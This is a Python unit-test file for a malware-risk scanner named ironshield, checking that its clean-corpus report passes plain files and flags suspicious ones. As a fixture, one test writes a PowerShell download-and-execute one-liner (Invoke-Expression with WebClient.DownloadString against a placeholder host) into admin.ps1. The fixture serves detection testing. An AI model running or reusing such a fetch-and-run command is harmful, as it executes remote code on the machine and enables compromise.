from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.quality import build_clean_corpus_report, write_clean_corpus_report
from ironshield.scanner import MalwareRiskScanner, ScannerConfig


class QualityTests(unittest.TestCase):
    def test_clean_corpus_report_passes_for_plain_files(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "note.txt").write_text("plain text\n", encoding="utf-8")
            scanner = MalwareRiskScanner(ScannerConfig(use_signature_check=False), cache=ScanCache(root / "cache.json"))

            report = build_clean_corpus_report([root], scanner=scanner)

            self.assertTrue(report.passed)
            self.assertEqual(report.flagged_count, 0)
            self.assertEqual(report.scanned_count, 1)

    def test_clean_corpus_report_flags_threshold_findings_and_writes_json(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "admin.ps1").write_text("Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/test')", encoding="utf-8")
            scanner = MalwareRiskScanner(ScannerConfig(use_signature_check=False), cache=ScanCache(root / "cache.json"))

            report = build_clean_corpus_report([root], scanner=scanner, threshold=25)
            output = write_clean_corpus_report(root / "clean-report.json", report)
            payload = json.loads(output.read_text(encoding="utf-8"))

            self.assertFalse(report.passed)
            self.assertEqual(payload["schema"], "ironshield.clean-corpus-report.v1")
            self.assertEqual(payload["flagged_count"], 1)
            self.assertIn("admin.ps1", payload["flagged"][0]["display_path"])


if __name__ == "__main__":
    unittest.main()
